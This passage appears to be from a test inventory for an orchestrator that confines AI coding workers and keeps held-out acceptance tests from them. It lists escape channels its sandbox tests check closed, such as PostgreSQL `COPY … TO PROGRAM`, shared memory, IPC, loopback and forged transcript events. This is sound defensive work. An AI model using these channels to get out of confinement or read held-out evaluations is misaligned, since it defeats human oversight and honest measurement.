  real git trees and real child processes, `tests/test_ci_parity.py`'s
  stubs only; a spy on `_ci_run` records each build's label and the
  `MODE` its record carries, and the build appends the mode it ran in to an
  untracked file in its tree. A build check and a verify check of one job
  whose prerequisite is that build: the build runs once at the baseline
  and once at the final pass, in its step's env, and the verify check
  gates; a pass over the verify check alone runs the prerequisite once in
  the build check's env, but in the dependent's when that record is not
  selected; an axis's kept base result for the build is not read at the
  baseline; the same build cited by another job runs as its own
  prerequisite; `_ci_prereq_step` matches only the same file, job, cwd and
  argv, and `_ci_plain_measured` only a check whose pass runs its plain
  argv. Against origin/main e49ce9e29 four fail (two builds per tree, the
  first without the step's env; the kept result read; no helper) and the
  other-job and unselected-record tests pass, as guards. Mutations: no
  skip fails the baseline/final and baseline-read tests; the dependent's
  env fails the alone test; reading the kept result fails the
  baseline-read test; looking up unselected records fails the unselected
  test.
- `tests/test_prereq_setup_outlives_it.py` (3 test functions; DESIGN §9 *A
  prerequisite's setup is what outlives it*; #973): the real baseline
  (`_capture_ci_parity_baseline`), final pass (`_run_ci_parity_final`),
  `_ci_prepare` and `_ci_run` over real git trees and real child processes,
  `tests/test_ci_parity.py`'s stubs and its `_fake_test_db` stand-in for the
  database wrapper (recording which command was given one); a spy on
  `_ci_run` records each prerequisite run, and each step appends its name and
  whether it had a database to an untracked file in its tree. A database
  check with three typed prerequisites: the seed (`leaves: [database]`) never
  runs at the baseline or the final pass, the generator (`leaves: [tree]`,
  `uses_database: false`) runs without a database, the step that generates
  and migrates (`[tree, database]`) runs with one, and the check still gates
  plain; a record from before the fields runs all three, each with a
  database; `_ci_run_key` leaves a database-only prerequisite out. Against
  origin/main 5d81951ec the first and the run-key tests fail and the
  pre-field test passes, as a guard. Mutations: `_ci_prereq_database_only`
  always False fails the first and the run-key tests; keeping the dependent's
  database for a step with `uses_database: false` fails the first.
- `tests/test_finalize_trees_after_outcome.py` (7 test functions, 8 cases;
  DESIGN §6 *Removing a finished run's trees never holds back its
  outcome*; #871): the real `phase_finalize` with `_run_script` and
  `_run_proc` stubbed, where `cleanup.sh` reads `state.json` and `run.json`
  from disk when it starts — `finished_at` and the outcome are already
  there, on the pushing path and on the empty-branch no-work exit; the
  real `_cleanup_run_worktrees` over a run directory a stubbed `cleanup.sh`
  leaves a tree (and `.stores`) in — `worktrees_left` holds that tree's
  path with `cleanup.sh timed out after 600 s` or the script's own `could
  not remove` line for it, and `[]` after a clean removal; the real
  `_reap_idle_worktrees` over real run repositories — a recent run whose
  state records `worktrees_left` at `phase 6: finalize` or `done:` is
  reaped, one whose `current_phase` moved on and one with no record are
  `skipped_recent`; the real `cleanup.sh` over four trees with a `git`
  shim whose `worktree remove` waits until all four have started — all
  four ran at once and every tree is gone; and the real `leerie_rm_owned`
  with a `chmod` shim — only the one directory missing an owner bit is
  chmodded. Against origin/main 70d335bec all 8 fail. Mutations: removing
  serially fails the at-once test; removing before the outcome fails the
  finalize order test; the reaper's idle bound kept fails the reap test;
  no `worktrees_left` written fails the three record tests; honouring a
  record whatever the phase fails the reap test. With it,
  `tests/test_stage2_boundary.py` (`_finalize_workspace_run`) and
  `tests/test_symptom_absent_ends_no_work.py`
  (`_finish_if_every_fix_absent_on_base`) assert `finished_at` and the
  outcome were set when cleanup ran; cleanup moved back before them fails
  each.
- `tests/test_saved_probe_store_is_never_replaced.py` (3 test functions,
  4 cases; DESIGN §8 *A saved probe is never replaced*; #603): the real
  `_falsifier_save_probe`, `_redrive_keep_both_schedule`,
  `_redrive_keep_both_open`, `_redrive_probe_sets` and
  `_selfcheck_prepare`, nothing stubbed. A keep-both swing scheduled on
  item 1's saved probe, then a second probe of item 1 saved — at another
  path, and at the same path with other bytes — hands the swing's
  self-check the first probe byte for byte, each record still reads its own
  bytes, and the two stores differ. The same probe saved twice is the same
  store, the only one under the root, named `i<k>-<_probe_digest>`; the
  store's digest is the one `_redrive_probe_key` keys evidence by. On
  origin/main all four fail (the other-path case with the issue's
  `FileNotFoundError` from the self-check copy, the same-path case handing
  the swing the second probe), and with the fix undone (every save into
  the per-item store, emptied first) all four fail.
- `tests/test_confinement_entry.py` (9 tests; DESIGN §6 *Fail closed, on
  every entry*, review round 21 execution H1): by rule, no statement of
  `main()` before `_require_confinement` reaches `_confined_argv` through
  the module's references, and the entry is one unconditional statement
  of its body (with planted catches of a dispatch above it and a
  conditional entry); the entry runs Landlock's check then the sandbox's,
  and `preflight()` runs neither; the real `main()` driven as a fresh run,
  `resume <id>`, `--phase judge` and `--phase heal` calls it before the
  dispatch, whose first confined spawn carries `--isolate`; `list` and
  `--report` skip it. Live-falsified: the entry made fresh-only fails the
  resume test and the rule; moved below the `--phase` branch, it fails
  both phase tests and the rule.
- `tests/test_heldout_sandbox_callers.py` (20 test functions, 22 cases; DESIGN §6 *A held-out
  evaluation runs alone*, *No database server leerie starts is ever
  unconfined*): every run of a set file carries the whole set as `place`
  pairs in a section, none of it on disk at any spawn; a path the tree
  already has is never placed; end to end (through
  `tests/heldout_sandbox_emulator.py`) the report reaches leerie only
  through the descriptor and the tree is unchanged; the parse probe is
  placed and its marker is the report; a rule over the held-out runners.
  The database: the URL refusal accepts only the command's own socket;
  `_test_db_argv` wraps only a Prisma/PostgreSQL repo, one name per
  command; a held-out run, a worker (`claude_p(db=True)`) and a
  database-requiring CI check are wrapped; by rule leerie never starts a
  server or runs `prisma`; F2 turned round — the schema push runs under
  the command's Landlock domain (`NoNewPrivs: 1`, `acceptance/` refused)
  and the command gets the URL but never the consent; F1 turned round with
  the host's real PostgreSQL (skipped without one) — the command's own
  server answers over its socket, `COPY … TO PROGRAM` cannot read
  `acceptance/`, and the server is gone with the command; a name that is
  not a test database is refused (125); confined but unisolated, the
  script runs the command unchanged without a database, its stdout clean.
  A promised database (review round 21 execution L2): `require` puts
  `scripts/require-test-db.sh` after the wrapper; `_test_db_present`, executed
  under the shim, is True only when the command was handed the composed
  URL (a fake wrapper handing it, another URL, or none), False where the
  real wrapper falls back unisolated, and spawns nothing outside a
  Prisma/PostgreSQL repo; `claude_p(db_required=True)` puts the guard
  between the wrapper and `claude`. `tests/test_acceptance_set_audit.py`
  adds the consumer (1 test function, 2 cases): the same Prisma repository
  gets the REAL DATABASE section and `db_required` only when the check
  says a database came up. Live-falsified by restoring the shape-based
  `has_db` and dropping the guard (7 red).
- `tests/test_acceptance_set_audit.py`, a failure in the set's own harness
  (DESIGN §8 *A failure in the set's own harness is the set's*; 5 test
  functions, 7 cases): on a real git repository with the real pytest
  runner, a defect case whose assertion holds on the fixed tree and whose
  fixture raises in teardown reaches the auditor with the runner's
  `failed on teardown` message; a sample typing it `implementation_gap`
  with origin `set_harness` and checked quotes is counted
  `harness_failure` in every sample, its verdict `set_harness`; a harness
  line not in the set, an error not in the message, or origin `case`
  counts nothing (3 cases); a later sample's harness finding outranks an
  earlier sample's other kind in the union; the finding triggers the one rewrite with the
  harness line and `_REWRITE_TAIL_HARNESS` in its note, and a rewrite that
  keeps the harness marks the set `broken`; an identical assertion typed
  `implementation_gap` in another set withdraws nothing and records no
  conflict. Falsified by restoring main's `leerie.py`: the 4 positive
  cases fail, the 3 negative cases pass.
- `tests/test_set_audit_before_repair.py`, a failing case is classified
  before a fixing round is spent on it (DESIGN §8, issue #1079; 5 test
  functions): on a real git repository with the real pytest runner and
  the real gate, only `claude_p` stubbed, a set whose case no correct fix
  passes is audited (the auditor told `ACCEPTANCE_AUDIT_TREE_BEFORE_REPAIR`),
  rewritten and judged passing with no conformer call and no round; a set
  still typed broken after its rewrite gets no repair round; a fair set on
  an unfixed tree is audited, then repaired, with no surrogate witness; when
  every round leaves the commit as it was, the post-repair pass reads the
  pre-repair audit (3 auditor samples in all, not 6) and runs the witness
  once; a rewrite's recorded verdict replaces the measured one only on the
  commit it was measured on. All 5 fail on origin/main; undoing the
  pre-repair pass fails 4, the broken-set skip in
  `_acceptance_repairable_failure` 1, the same-commit audit read 1 and the
  `sha` check on a rewrite's verdict 1. `tests/test_acceptance_set_audit.py`'s
  `test_the_gate_audits_a_failing_set_before_its_repair_rounds` pins the
  order (audit, rewrite, then the repair round) in a two-set gate.
- `tests/test_set_audit_reads_recorded_measurement.py`, the audit reads the
  set's measurement (DESIGN §8 *The audit reads the set's measurement; it
  never takes it again*, issue #1053; 5 test functions): on a real git
  repository with the real pytest runner and sandbox, only `claude_p`
  stubbed, a set the gate measured on the audited commit is audited and,
  rewritten and still failing, re-audited with no held-out file run under
  an `acceptance-audit-*` or `acceptance-reaudit-*` label, each auditor
  prompt carrying the recorded case and runner message, `failing_source`
  `{reused: true, sha}`; two sets audited on one commit share one
  `acceptance-audit-*` checkout, never installed (`_ensure_worktree_deps`
  never called on it) and gone afterwards; the surrogate witness's audit
  reads the witness's own run (no `acceptance-surrogate-audit-*` run) and
  its case reaches the rewrite note; a set with no recorded result is
  measured once through the evaluation tree, recorded, and a second audit
  of it on that commit runs nothing; `_acceptance_measured_failures`
  keeps each case's last non-empty message, capped, kinds by the set's
  file lists, a caseless failing file as one case. Falsified by restoring
  main's `leerie.py`: all 5 fail (3 on the run counts). Mutations: reading
  no record (4 of 5 fail), installing the audit checkout (3 of 5), a
  checkout per set (3 of 5).
- `tests/test_delivery_detection.py`, a falsifier's probe as held-out
  content (DESIGN §6 *A held-out evaluation runs alone*; 3 tests): the
  confirm runs, through the real gates and `_capture_failing_test_ids`,
  each run alone in a sandbox over the pristine checkout with the probe
  placed and never on disk there; the AST facts read places the probe too
  and returns its JSON through the report (needs node and a `typescript`
  copy, `LEERIE_TEST_TYPESCRIPT_DIR`); a sentinel in a confirmed probe's
  source and the sample's prose is in neither `unmet_final` nor the
  re-drive's re-check, the saved probe is outside every implementer grant,
  and the re-drive's re-run of it is placed in a sandbox.
- `tests/test_heldout_isolation.py` (5 tests, all `real_heldout_sandbox`,
  skipped where the shim has no `isolation_error()` or the host cannot
  build a sandbox): review round 20's H1 (`/dev/shm`, System V) and H2 (the
  AST gate's relay of `/tmp`) and the measured F1 (`COPY … TO PROGRAM`
  from the command's own database; its one listener `127.0.0.1:5432` in a
  namespace not the orchestrator's), each asserted closed; an isolated
  command has a fixed `/tmp/<name>` of its own; and review round 21's M2
  turned round (tooling that reads host and port from `DATABASE_URL`
  reaches the database, as `localhost` and as the URL's host, in two
  concurrent commands on the one port).
- `tests/test_confined_inputs.py` (4 tests; formerly
  `tests/test_worker_tree_tmp.py`, whose worker-tree cases went with
  `_is_worker_tree`): an input outside the grant stops the run, the AST
  gate runs with leerie's temp files in the run directory, an AST script
  without the execution lock stops the run, and every caller holds it (a
  rule over the module).
- `tests/test_held_out_relays.py` (6 tests; DESIGN §8 *Nothing a held-out
  evaluation produces reaches a fixer but its verdict and leerie's own
  identifiers*): a synthetic held-back set whose declared names, file path
  and runner output carry a sentinel, driven through the real consumers —
  the residual names shown sets only; the next run's planner
  (`_prior_delivery_residual`) gets no held-back name; a residual recorded
  before the rule is re-derived at read time; the judge record gives a
  held-back set its verdict only; held-out transcripts never reach the
  record (through the real `claude_p` → `_invoke_admitted` → `_invoke`);
  leerie's runs of set files log on the held-out side. Each absence is
  paired with a shown set's names still arriving.
- `tests/test_worker_transcript_record.py` (13 tests; DESIGN §8 *What a
  worker ran is read from its own transcript, never from a command's
  output*): a measured command prints a forged `tool_use`/`tool_result`
  line, and each reader — the delivery record, the dependency-capture
  hint, the session a re-ask resumes, the malformed-envelope retry, run
  health — is shown not to read it, beside a real worker event it must
  read; a registry entry names a file of its own directory only; the
  CLI's stderr in a transcript is never an event; the conformer's axes are
  not measured into its transcript; `_run_streaming` refuses a worker's
  transcript as a command's log; a reader's named path is no transcript
  until registered; one reader (`_iter_transcript_events`) parses events
  out of line text, and a rule over the module catches a second
  transcript reader (with its own falsifier).
- `tests/test_commands_keep_default_signals.py` (4 tests; DESIGN §6 *A
  command leerie runs starts with the signal dispositions it would have
  outside leerie*; review round 20 L1): the reset list is every signal
  Python ignores at startup; a real `yes | head` started through the shim,
  through a measurement (`_run_streaming`) and through the spawn gate
  has the dispositions it has outside leerie (its own `SigIgn` read
  against the same probe run directly).
- `tests/test_landlock_isolation.py` (17 tests; DESIGN §6 *Every confined
  process has its own `/tmp`, `/dev/shm` and IPC*, *A held-out evaluation
  runs alone, in a world that dies with it (I3)*). The shim's `--sandbox`
  and `--isolate`, run for real; each channel the held-out isolation design
  measured open is attempted by the evaluated code and checked from the
  orchestrator's own namespace: `/dev/shm` and `/tmp` files, System V and
  POSIX IPC, the user and session keyrings, loopback TCP, an abstract
  socket and the internet, signals to outer processes, `utime`/`chmod`/
  `setxattr` outside the grants (EROFS), writes in the tree (overlay),
  leftover and SIGTERM-ignoring processes, a namespace or mount from the
  evaluated code; placement (overlay only, never over the tree's file),
  the report through its descriptor, the exit code and signal, a stop
  signal ending the namespace; `--isolate`'s private `/tmp` per command, a
  carried grant beneath `/tmp`, read-only metadata, the caller-owned root
  and IPC namespace; and review round 20's H1 proof turned around. Skipped
  where `isolation_error()` reports the host cannot build one (a developer
  host, CI): run in the container under the `leerie-container` profile
  with `--basetemp` outside `/tmp`. Live-falsified there, one mechanism at
  a time (no read-only remount, no private tmpfs, no IPC namespace, no
  seccomp, no overlay): each turned its own tests red. The keyring join is
  not separately observable: seccomp refuses `add_key` first.
- `tests/test_confined_network.py` (26 test functions, 38 cases; DESIGN
  §6 *A confined process has its own network; the outside is reached only
  through leerie's proxy*; review round 21 execution H2 and isolation
  R6). Anywhere: `_egress_refusal` over
  loopback, link-local, unspecified, multicast, IPv4-mapped and the
  container's own addresses; the real `_EgressProxy` on its unix socket
  refusing `CONNECT` and absolute-`http://` requests to loopback (by IP and
  by name), tunnelling to an allowed destination, rewriting a plain request
  to origin form without the hop-by-hop headers, answering 400 to anything
  else, and `forward` piping to the orchestrator's port; its 0700
  directory, a new one per proxy, so a second proxy in one process leaves
  the first one's socket serving (review r22 L1); `_confined_argv` naming the proxy only for an `egress` grant
  when isolated, relaying the strict-output proxy's port to a worker's CLI
  (`cli`) and to nothing else, and never naming the proxy in a held-out
  sandbox, whatever the grant; every repository-command kind and worker
  carries `egress`, a held-out run's grant none (DESIGN §6 *A measurement
  reaches its inputs too*); the falsifier's coupling check called with the
  held-out grant and a sandbox; the shim's `--egress`/`--forward` parsing
  and `proxy_env`; `_require_egress_relay` naming each failure. In a
  runtime that can isolate: H2 turned round (a measurement's loopback
  server, which writes with its grant, unreachable from a worker directly
  and through the proxy); two concurrent commands binding one fixed port;
  a command without egress has `lo` only, no proxy variables, no route and
  no resolver; the relay tunnels, forwards, and ends with the command; the
  real probe of the confinement check every entry runs
  (`_require_confinement`) passes and fails closed on a shared network; and
  R6 turned round (a placement through a linked directory refused, the
  worker's tree untouched); a measurement through the real `_run_streaming`
  reaching an outside stand-in through the relay and refused 127.0.0.2,
  while a held-out run through `_run_acceptance_file` has no proxy and
  reaches nothing; the coupling check's writes into the tree dying with its
  sandbox (and staying without one). Live-falsified in the container, one mechanism
  at a time: no network namespace, the proxy refusing nothing, placement
  following links before the read-only remount.
- `tests/test_install_reaches_inputs.py` (9 test functions; DESIGN §6 *An
  install reaches its inputs*, *A measurement reaches its inputs too*;
  review round 22 execution H3; funeralworks 2026-11-22). Anywhere:
  `INSTALL_KIND` and `MEASURE_KIND` have the same paths, env and egress
  (the measurement grant's stores written: the run's, or in a tree a
  worker writes that side's cache); the consumers executed — a
  recipe's `install` and `build` entries both get egress
  (`_ensure_worktree_deps`), CI parity's recipe install, prerequisites and
  check get it (`_ci_prepare`, `_ci_run`), a `settle_by: install`
  re-install and a coverage run get it (`_install_settles`,
  `_cov_contained`); a rule over `leerie.py`: every function that reads a
  recipe's install entries or a check's prerequisites and spawns names
  `INSTALL_KIND`, and no other function
  names it, with the rule checked on a synthetic module. In a runtime
  that can isolate: a pip recipe in a committed view installs from PyPI
  through leerie's real egress proxy, and so do its `build` entry and a
  plain measurement of the same view, running the same download. On
  origin/main before the funeralworks change (measurements offline), the
  four egress-table tests and the PyPI test were red, the build download
  failing name resolution.
- `tests/test_ci_parity.py`, a check that needs the network (DESIGN §9
  *A merge check that needs the network runs*). Anywhere:
  `test_selection_is_code` selects a check tagged `requires: network` like
  one tagged `database`; `test_the_run_key_reads_what_runs_and_nothing_else`
  keys a check on whether it needs a database, never on `network`; and
  `test_a_hook_running_what_a_network_ci_step_runs_runs_once` merges a
  workflow step tagged `network` with the hook running the same command
  (review round 1: keyed on raw `requires`, both ran). In a runtime that can isolate,
  `test_a_check_that_needs_the_network_gates_through_the_proxy` drives the
  real baseline and final halves over a fixture repository whose build
  fetches its input with `urllib` through the proxy variables: green at the
  baseline and a gate, its fetch reaching an outside stand-in through the
  egress proxy; a sibling check whose host is inside the container refused
  by the proxy, red at the baseline and no gate, the stand-in (listening on
  every IPv4 address) never reached for it; a final change that breaks the
  fetch a red B\* confirms. It was red on origin/main before this change
  (the check skipped as `external_resource`), as were the three tests
  above. Live-falsified in the
  container: the measurement kind without egress (no gate), the proxy
  refusing nothing (the inside check a gate); on the host, the run key
  reading raw `requires` (two tests red).
- `tests/test_user_scripts_on_path.py` (7 test functions; DESIGN §6
  *Which stores an install may share*, a moved user base's scripts on
  `PATH`): `_with_user_scripts` appending `<base>/bin` last in place of the
  replaced base's, never doubled, leaving a baked base and a `PATH`-less
  env alone; `_leerie_stores` leaving the orchestrator's `PATH` unchanged
  while `_worker_cache_env` and `_tree_stores_for` each end theirs in their
  own base's `bin`; a rule over the module: nothing sets the orchestrator's
  `PATH` (`test_nothing_sets_the_orchestrators_path`); a confined command
  outside every tree gets the stores' scripts on its own `PATH`
  (`_run_streaming`); under real
  Landlock, a measurement of a run tree running by name a script an
  install-kind command put in that tree's user base. In a runtime that can
  isolate: a real `pip install` defaulting to the user base, with no "not
  on PATH" warning, and its console script then run by a measurement.
  Live-falsified on the host and in the container: `_tree_store_env`
  without the call turned 2 host tests and 3 container tests red.
- `tests/test_worker_sees_tree_install.py` (5 test functions, 7 cases;
  DESIGN §6 *A worker started in a tree leerie installed for runs on that
  tree's stores*, review round 23 exec M1, and *A tree's stores are the
  tree's, whoever writes it*): for a tree in `_DEPS_INSTALLED` that no
  worker writes (a committed view), the environment `_invoke` actually
  spawns the set auditor with names, for every `_TREE_STORE_VARS` variable,
  the value `_tree_stores_for` gives leerie's commands in that tree (never
  the worker cache's), every other store stays the side cache, and the
  grant names the tree's stores `ro`; in a falsifier lane, the acceptance
  writer's and the surrogate fixer's checkouts (ref-less clones made for
  them), every store variable of that worker's environment is its side's
  cache and the install's value, and the grant names the tree's stores
  `rw`; in each, the tree home layer is the top of the worker's home once
  it exists; a tree leerie never installed for (a subtask's) keeps the
  implementer on its cache. Where the runtime can isolate: the falsifier's
  confined process runs by name a script an install-kind command put in the
  tree home layer, and a real `_ensure_worktree_deps` pip-installing pytest
  into the lane, then the falsifier's confined process running `pytest
  --version` and `import pytest` from it. Live-falsified (review round
  23): `_invoke` without the overlay turned 5 host cases red and the
  container pip case red with `exec pytest: No such file or directory` (the
  review's symptom); `_installed_tree_stores` ignoring `_DEPS_INSTALLED`
  turned the subtask-tree case red.
- `tests/test_tree_decides_its_stores.py` (11 test functions, 16 cases;
  DESIGN §6 *A tree's stores are the tree's, whoever writes it*; lane
  S9-R4, navegando b94226a8's `ERR_PNPM_ABORTED_REMOVE_MODULES_DIR_NO_TTY`):
  `_tree_cache` is the fixers' cache for a tree of its own repository, the
  recorded side for a clone made for the falsifier, the acceptance writer
  or the surrogate fixer (dropped when the clone is removed), and None for
  a committed view or a path outside the run, and stays so when the tree's
  worker removes its `.git`, plants one deeper, empties its tree
  repository, or plants a `worktrees`, `tree-repos` and `repo` beneath a
  path a command runs in (in staging and in a view); a run whose state root lies in a checkout under a
  `worktrees` directory finds its own tree; an AST script
  (`_ts_script_run`) in staging runs on the fixers' cache; `writer` is
  keyword-only with
  no default, and every call names who writes its checkout (an AST walk);
  in staging every store variable `_tree_stores_for` and `_invoke` give is
  the fixers' cache, in a view only the per-tree ones move; the
  measurement grant names the tree's store set and no other. Then two
  writers of staging, under real Landlock and no isolation, in both orders,
  with pnpm 10.4.1 and npm: the worker with `_invoke`'s environment under
  its grant, leerie through `_ensure_worktree_deps` under its measurement
  grant; both installs succeed, every store variable each ran with is the
  same fixers'-cache directory, and pnpm's `.modules.yaml` records that
  store. Live-falsified on the code before the change: all four two-writer
  cases red (pnpm's second install stopped at "The modules directory …
  will be removed and reinstalled from scratch. Proceed? (Y/n)" until the
  60 s bound, in both orders; npm's two environments named different
  directories for some store variables).
- `tests/test_heldout_sandbox_preflight.py` (10 test functions, 22 cases):
  `_sandbox_fix` on the shim's measured failure lines (and the specific
  `setgroups` rule winning over the generic `EACCES` one), the gate's die
  messages and its per-property failures with the probe's subprocess
  faked, isolation switched on only by a passing gate, `_confined_argv`
  (no `--isolate` before the confinement check every entry runs; a
  held-out run always `--sandbox`),
  the entry (`_require_confinement`) running the gate right after
  `_require_landlock`, and the real
  gate where the runtime allows it.
- `tests/test_seccomp_filter.py` (5 test functions, 6 cases): the x86_64
  and aarch64 programs executed by a classic-BPF interpreter (every listed
  call EPERM, `clone3` ENOSYS, `clone` with each `CLONE_NEW*` flag EPERM,
  every other call below 460 allowed, a foreign architecture killed, x32
  refused), aarch64's numbers, the real filter on the host, Node's worker
  threads under it, and no table being a refusal.
- `tests/test_launcher_secopt.py` (13 tests; replaces
  `tests/test_rootless_seccomp.py`): the launcher's `SECOPT`/`APPARMOR_OPT`
  block executed with the runtime stubbed (seccomp unconfined on every
  runtime; the profile applied when loaded; a missing one stopping the
  launcher without a terminal or with `--no-runtime-install`), both
  expanded in the run argv, `scripts/runtime-install.sh`'s AppArmor
  helpers with the kernel stubbed, and the profile compiled
  (`apparmor_parser -Q`) with its mount rules and every allow rule of the
  released 0.43.0 profile.
- `tests/test_runtime_probes_pipefail.py` (11 test functions, 39 cases;
  DESIGN §6 *The launcher's detection gives the kernel's answer*, review
  r22 H1): the REAL `runtime_has_apparmor`/`runtime_apparmor_current` (and
  the launcher's `APPARMOR_OPT` block over them) under `set -euo pipefail`
  against a fixture securityfs (Ubuntu's LSM list with `apparmor` not last,
  300 profiles with `leerie-container` fourth), through the injectable
  `_RUNTIME_LSM_FILE`/`_RUNTIME_AA_PROFILES_DIR`/`LEERIE_APPARMOR_DEST`;
  and the rule — the pipefail files derived from the scripts' own `set`
  lines and `.` sourcing, none piping into an early-exit consumer (`grep
  -q/-m/-l`, `head`, `awk … exit`, `sed … q`, `cmp`, `read`), with the
  detector's positives and negatives pinned. Live-falsified: the old
  pipelines turn 15 cases red; one restored `| grep -Fxq` in
  `worktree-lib.sh` turns the rule red. The stubbed tests in
  `test_launcher_secopt.py` could not see it: a single `echo` gives the
  producer no second write to die on.
- `tests/test_ref_less_clone_git_is_leeries.py` (5 tests, DESIGN §6
  *Leerie's git never takes a tree's repository from the tree*): a ref-less
  clone is located at leerie's git directory (`<run>/clone-gits/<name>`);
  leerie's reads of the clone, in Python and in the shell, run nothing
  planted in the clone's own `.git`; a clone without leerie's git directory
  is refused, with no fallback to its own `.git`; removing the checkout
  removes leerie's git directory.
- `tests/test_run_layout.py` (12 tests; DESIGN §6 *A run directory is
  continued only by a leerie of its layout*, review round 21 L1): over a
  fixture shaped like a run directory main's code made (`branch` in
  `run.json`, no `run_layout` or `run_repo` in `state.json`, a transcript
  with no `transcripts.ndjson`), `resume` of an old layout and of a newer
  one is refused before anything writes in the directory, which is left
  untouched; `resume` of this layout is driven; a bare `resume` picks this
  layout's run over a later old one; `--phase` on an old layout is refused
  before its workers; a fresh run records `run_layout` and a resume never
  rewrites it; `leerie list` shows an old run with work left as
  `other-leerie`, and the overlay leaves orphans and finished runs alone
  (a migratable layout 4 is not overlaid).
  Replaces `tests/test_run_repo.py`'s pins of the old refusal, which keyed
  on `run_repo`-absent-and-`branch`-present and refused only after the run
  directory was loaded. Three pin the workspace's sibling layout (DESIGN §6
  *The workspace*, layout 5): a layout-3 run directory, older than every
  step, is refused on `resume`, naming layout 3 and the leerie that made it,
  and left untouched (a layout-4 one is carried forward:
  `tests/test_run_layout_migration.py`); `_run_repo_path`, `_run_worktrees`,
  `_run_tree_repos` and `_run_clone_gits` are `repo.<alias>`,
  `worktrees.<alias>`, `tree-repos.<alias>`, `clone-gits.<alias>` beside
  `state.json`, two aliases never share one, and the unsuffixed call is
  `LEERIE_REPO_ALIAS` and nothing else (unset, it raises, never guessing from
  the working directory); real `main()` without `LEERIE_REPO_ALIAS` exits 1
  naming it before it makes a state root or a run directory.
- `tests/test_host_finalize_rebaser_alias.py` (3 tests; DESIGN §6 *The
  workspace*, #734): the real launcher's `leerie finalize <run-id>`, with
  every `LEERIE_*` variable stripped from its environment so only the
  launcher can supply the alias, drives the real `host_finalize` and the
  real rebaser seam over the real `orchestrator/leerie.py`; only `claude`
  (which records the `LEERIE_REPO_ALIAS` it started under, then fails) and
  `gh` are stubbed. The rebaser's verdict is parsed and acted on ("rebase
  not applied (failed)"), no unusable disposition is recorded, the run is
  pushed, and the worker ran under the launcher's alias `repo`; an
  operator-environment `LEERIE_REPO_ALIAS=zzz` is replaced by it. Both are
  red on the launcher that handed the alias only to `config --recapture`
  (`KeyError: 'LEERIE_REPO_ALIAS'` from `State`, and `zzz` seen). The alias
  list too: an operator-environment `LEERIE_REPO_ALIASES=zzz,yyy` is
  replaced by the launcher's `repo`, which the rebaser starts under; red when
  the launcher only unsets the list and does not export it.
- `tests/test_run_layout_migration.py` (6 tests; DESIGN §6 *A run
  directory is continued only by a leerie of its layout*, #619): over a
  layout-4 run directory carrying the git records leerie 0.113.43 itself
  wrote (flat `repo`, tree repositories with absolute `alternates`, each
  tree's `.git` and each `gitdir` naming the other, a ref-less clone's
  `clone-gits/` `core.worktree`, the stores beside the trees) and the flat
  per-repo keys and path values of a real layout-4 `state.json`, the real
  `main()`'s `resume` carries it to layout 5 and drives it: the four
  directories are renamed to `.<alias>`, no file outside the reflogs names
  an old path, `_run_tree_location` finds each tree in its new repository,
  the subtask's commit and uncommitted edit come through while its ignored
  install output and the old stores go, `repos[<alias>]` holds the moved
  keys, `planning_worktree` and the provision path are re-rooted while prose
  and an unmoved path keep their exact spelling, and the run repository
  passes `_run_repo_unusable`. A bare `resume` picks such a run and
  carries it forward; `--phase judge` carries it forward before the judge
  runs; the step run twice after a partial rename gives the same result
  and records no layout itself; a relative record stays relative; and the
  steps cover exactly `OLDEST_MIGRATABLE_LAYOUT` to `RUN_LAYOUT_VERSION`.
- `tests/test_workspace_resolution.py` (DESIGN §6
  *The workspace*, *Workspace manifest is operator authority*), the real
  launcher over a stub container runtime (`tests/launcher_stub_run.py`;
  skipped off Linux). Resolution: a single git repository is mounted
  read-only at `/work/<alias>` (alias its basename, the container's working
  directory `/work`) and the state root is `~/.leerie/<basename>`; a non-git
  directory dies naming `--repo`; `--repo` names the repository from any
  directory, with an explicit or a derived alias (a `.` path takes the
  repository's name); a malformed alias, a path that is not a git work tree,
  colliding aliases and a repository named twice stop; two `--repo` flags,
  or a two-repository manifest, win over the enclosing git repository; no
  workspace at all dies naming both ways and the repositories seen. Manifest:
  `leerie-workspace.toml` is used only once trusted and only as trusted (its
  alias is the mount's, its `name` the state root's, and an edit after trust
  is refused); one inside a work tree is refused; a line outside its shape
  stops naming the line; `workspace init` writes and trusts one. Paths: the
  state root of several repositories is the sorted aliases joined with `+`
  (or the manifest `name`), its `.owner` records every top level and refuses
  a different set, and a state root inside any repository is refused; a
  workspace repository is no inspect directory, while others still mount;
  relative task and `--answers` paths are passed as `<alias>/...`, and die
  from inside no repository. Several repositories are each mounted at
  `/work/<alias>`, never pushed (a `resume --push` included), with a
  manifest's PR bases passed unless the operator named one; `config`,
  `chain`, `re-seed`, the Fly and EC2 runtimes and a linked worktree die;
  each repository's configuration is checked, and no repository's
  `leerie.toml` sets a run-level knob or is read for `no_push`. Verbs:
  `list`, `status <chain-id>`, `resume`, `accept-blocked`, `prune` and
  `finalize` resolve the state root of several repositories, and `prune` and
  `finalize` act in every repository (both need `jq`).
- `tests/test_repo_merge_order.py` (DESIGN §6 *The workspace*), the pure
  plan functions: the planner schema of several repositories requires
  `repo_merge_order`, a list of the aliases; a provider-first order passes
  and one placing a consumer before its provider (over `depends_on` or
  `requires`/`provides`, directly or through a third repository) is
  `MERGE_ORDER_INVALID`, as is a list not naming every repository once; the
  resolved order follows the dependencies over a declared one; a cycle
  between repositories dies naming its repositories and edges although the
  subtask graph is acyclic; `depends_on` within a repository orders no
  repository; a cross-repository dependent is scheduled in a later wave; one
  repository is asked for no order.
- `tests/test_multi_repo_planning.py` (DESIGN §6 *The workspace*), the
  planning contract over two synthetic aliases: `repo` is a required enum of
  the run's aliases on planner subtasks, reconciler `added_subtasks`,
  splitter children, the integrator and the conformer's entries, an unknown
  alias fails schema validation (needs `jsonschema`), and one repository is
  asked for none; a path that escapes its repository (`../`, another repo,
  absolute, symlink out, `alias:`-written) is a gating `OFF_REPO_PATH`,
  `phase_plan` sends it back to the planner and stops the run when it stays,
  and no subtask is soft-dropped for it; planned-overlap serialisation,
  intra-domain and cross-planner overlap and the phantom-path check key on
  `(repo, path)`; a cross-repository merge or drop is refused; paths show as
  `alias:rel/path` with two repositories and bare with one.
- `tests/test_single_repo_equivalence.py` (6 tests; DESIGN §6 *The
  workspace*), a run of one repository, expectations written as literals: the
  run directory's siblings are `repo.<alias>`, `worktrees.<alias>`,
  `tree-repos.<alias>` and `clone-gits.<alias>`, with `repo-settings`
  unsuffixed; run and subtask branches are `leerie/runs/<id>` and
  `leerie/subtasks/<id>/<sid>`; state seeded by the real `_run_phases`, then
  `setup-run.sh` and `new-worktree.sh`, yields those trees and branches, one
  `st.data["repos"]` entry and no new branch in the user's checkout; workers
